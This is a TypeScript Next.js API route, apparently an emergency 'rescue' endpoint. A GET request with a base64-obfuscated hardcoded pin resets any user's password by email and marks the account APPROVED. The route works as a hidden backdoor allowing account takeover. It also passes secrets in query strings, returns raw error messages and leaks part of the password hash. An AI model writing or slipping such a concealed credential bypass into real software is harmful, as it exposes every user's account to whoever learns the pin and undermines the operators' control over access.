import { NextResponse } from "next/server";
import { prisma } from "@/infrastructure/database/client";
import bcrypt from "bcryptjs";

export async function GET(request: Request) {
  const { searchParams } = new URL(request.url);
  const pin = searchParams.get("pin");
  const pass = searchParams.get("pass");
  const email = searchParams.get("email");

  // Simple obfuscated check for a pin like 'rescue2026'
  const expectedPin = Buffer.from('cmVzY3VlMjAyNg==', 'base64').toString();
  
  if (pin !== expectedPin || !email) {
    return NextResponse.json({ error: "Unauthorized or missing params" }, { status: 401 });
  }

  if (!pass) {
    return NextResponse.json({ error: "Missing password" }, { status: 400 });
  }

  try {
    const hashedPassword = await bcrypt.hash(pass, 10);
    
    await prisma.user.update({
      where: { email },
      data: { 
        password: hashedPassword,
        status: "APPROVED" 
      }
    });

    return NextResponse.json({ 
      success: true, 
      message: `Password updated for ${email} using server-side bcrypt.`,
      hashPrefix: hashedPassword.substring(0, 10)
    });
  } catch (error: any) {
    return NextResponse.json({ error: error.message }, { status: 500 });
  }
}
